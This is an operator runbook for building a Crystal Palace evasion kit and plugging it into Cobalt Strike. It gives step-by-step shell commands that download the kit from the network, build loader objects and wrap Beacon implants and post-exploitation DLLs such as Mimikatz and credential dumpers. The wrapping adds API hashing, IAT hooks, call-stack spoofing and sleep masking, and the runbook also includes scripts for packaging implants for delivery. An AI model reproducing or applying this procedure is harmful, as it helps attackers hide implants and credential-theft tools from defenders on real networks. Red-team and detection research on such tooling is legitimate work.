# Runbook — Operator Procedure (Kali → Windows lab)

End-to-end procedure to build the kit on the CS teamserver host and use it in a Cobalt Strike engagement. Two distinct use cases:

- **Use case A (PRIMARY)** — Beacon evasion. Crystal Palace wraps the Beacon DLL automatically via `BEACON_RDLL_GENERATE`. No operator action needed after loading the `.cna`.
- **Use case B (SECONDARY)** — Post-ex evasion. Crystal Palace wraps every post-ex DLL (Mimikatz, credential tools, recon DLLs) via `POSTEX_RDLL_GENERATE`. Fires automatically.

Both flows require the Crystal Palace loader objects to be pre-built on the teamserver host.

---

## Phase 0 — One-time setup on the teamserver host

### 0.1 Install toolchain

```bash
sudo apt update
sudo apt install -y mingw-w64 nasm openjdk-17-jdk make zip git curl
```

Verify:

```bash
x86_64-w64-mingw32-gcc --version | head -1   # MinGW-w64 GCC
nasm --version                                 # >= 2.15
java -version                                  # must be 17 — Java 21+ breaks crystalpalace.jar with NoSuchMethodError
```

### 0.2 Get the repo on the teamserver

```bash
cd ~/crystal-kit-cobalt
ls    # should see README.md, crystal-kit-cobalt/, docs/, LICENSE, NOTICE.md
```

### 0.3 Download Crystal Palace dist (BSD, Raphael Mudge)

```bash
mkdir -p external/crystalpalace
curl -fsSL https://tradecraftgarden.org/download/cpdist-latest.tgz \
   | tar -xz -C external/crystalpalace/
chmod +x external/crystalpalace/dist/{link,piclink,coffparse,linkserve}
export CRYSTAL_PALACE_HOME=$(pwd)/external/crystalpalace/dist
```

Add `CRYSTAL_PALACE_HOME` to the teamserver's environment permanently (e.g., `/etc/environment` or the systemd unit file) so it is available when the CS teamserver starts.

Sanity check:

```bash
ls "$CRYSTAL_PALACE_HOME"/crystalpalace.jar
"$CRYSTAL_PALACE_HOME"/link 2>&1 | head -3
```

Expected: `Usage: ./link <loader.spec> <file.dll|file.o> <out.bin> ...`

### 0.4 Get `libtcg.x64.zip` from upstream Crystal-Kit

```bash
git clone --depth 1 https://github.com/rasta-mouse/Crystal-Kit /tmp/ck
cp /tmp/ck/libtcg.x64.zip crystal-kit-cobalt/
rm -rf /tmp/ck
ls -la crystal-kit-cobalt/libtcg.x64.zip
```

### 0.5 Build loader objects

```bash
make -C crystal-kit-cobalt/loader all
make -C crystal-kit-cobalt/postex-loader all
```

Expected: `loader/bin/` and `postex-loader/bin/` each contain 8 `.o` + 1 `.bin` file.

---

## Phase 1 — Load the Aggressor Script

In the CS client on any operator's machine:

**Script Manager → Load → `crystal-kit-cobalt/cobalt-glue/crystalkit.cna`**

The teamserver will print to the script console:

```
[crystalkit] Crystal Palace evasion kit loaded.
[crystalkit] BEACON_RDLL_GENERATE  → loader/loader.spec (ror13)
[crystalkit] POSTEX_RDLL_GENERATE  → postex-loader/loader.spec (strings + $GMH/$GPA)
```

From this point, all new Beacons and post-ex DLLs are automatically wrapped with Crystal Palace. No additional operator steps required for normal use.

---

## Phase 2 — Use case A: Beacon evasion

The `BEACON_RDLL_GENERATE` hook intercepts every Beacon DLL that CS generates and wraps it through `loader/loader.spec`. CS receives the resulting PICO and stages/delivers it normally.

**What the operator sees:** no change to the normal CS workflow. Generate a Beacon profile, stage it via HTTP/S/DNS, deliver to target — Crystal Palace wraps it transparently.

**What changes on the target:**
1. The reflective loader is replaced with Crystal Palace's PICO
2. All Win32 APIs resolved via ror13 hashing (no plain `LoadLibrary`/`GetProcAddress`)
3. IAT hooks installed on `VirtualAlloc` / `VirtualProtect` / `VirtualFree` / `LoadLibraryA`
4. Draugr call-stack spoofing during callbacks
5. XOR sleep mask over the embedded Beacon DLL

### Manual wrapping (testing without a live CS session)

```bash
export CRYSTAL_PALACE_HOME=$(pwd)/external/crystalpalace/dist
./crystal-kit-cobalt/cobalt-glue/generate-implant.sh --dll /path/to/beacon.dll \
    crystal-kit-cobalt/cobalt-glue/build/beacon.crystal.bin
```

For manual operator delivery, bundle the PICO with the Crystal Palace demo stager:

```bash
./crystal-kit-cobalt/cobalt-glue/bundle-implant.sh \
    crystal-kit-cobalt/cobalt-glue/build/beacon.crystal.bin \
    crystal-kit-cobalt/cobalt-glue/build/crystal-drop.zip
```

---

## Phase 3 — Use case B: post-ex evasion

The `POSTEX_RDLL_GENERATE` hook fires automatically before CS spawns any post-ex DLL
(Mimikatz, Seatbelt, SharpHound, custom credential dumpers, etc.).

CS provides `$GMH` (GetModuleHandleA) and `$GPA` (GetProcAddress) addresses from the
target process. The hook patches these into the PICO at link time via
`dfr "patch_resolve" "strings"`. The post-ex DLL is XOR-masked inside the PICO and
only unmasked in memory at execution time.

**What the operator sees:** post-ex tools run with Crystal Palace evasion applied automatically.
No change to how you invoke them in the CS client.

### Manual wrapping (testing)

```bash
# --gmh and --gpa are real addresses from the target; use dummy values for local testing
./crystal-kit-cobalt/cobalt-glue/generate.sh /path/to/postex.dll \
    --gmh 0xDEADBEEF --gpa 0xCAFEBABE \
    crystal-kit-cobalt/cobalt-glue/build/postex.pico.bin
```

---

## Phase 4 — Cleanup / rollback

Unload the Aggressor Script:

**Script Manager → [select crystalkit.cna] → Unload**

After unloading, new Beacons and post-ex DLLs will use CS defaults again.

Local build artifacts:

```bash
make -C crystal-kit-cobalt/loader clean
make -C crystal-kit-cobalt/postex-loader clean
rm -rf crystal-kit-cobalt/cobalt-glue/build
```

---

## Troubleshooting

| Symptom | Likely cause | Fix |
|---|---|---|
| Script console shows no `[crystalkit]` output after loading | `.cna` not loaded on teamserver host | `crystalkit.cna` must be loaded from a client connected to the teamserver; the hook runs on the teamserver |
| Crystal Palace linker fails with `CRYSTAL_PALACE_HOME not set` | Env var not visible to the teamserver process | Set `CRYSTAL_PALACE_HOME` in the systemd unit or login profile before starting the teamserver |
| `loader objects not built` error | `make all` not run | `make -C crystal-kit-cobalt/loader all && make -C crystal-kit-cobalt/postex-loader all` |
| `$GMH`/`$GPA` are zero in POSTEX_RDLL_GENERATE | CS version too old | CS 4.8+ required for smart pointer injection in `POSTEX_RDLL_GENERATE` |
| Beacon crashes on sleep | Mask/unmask hook conflicts | Check `pico.c` — remove `mask_memory` / `cleanup_memory` calls from `_Sleep` / `_ExitThread` if present |
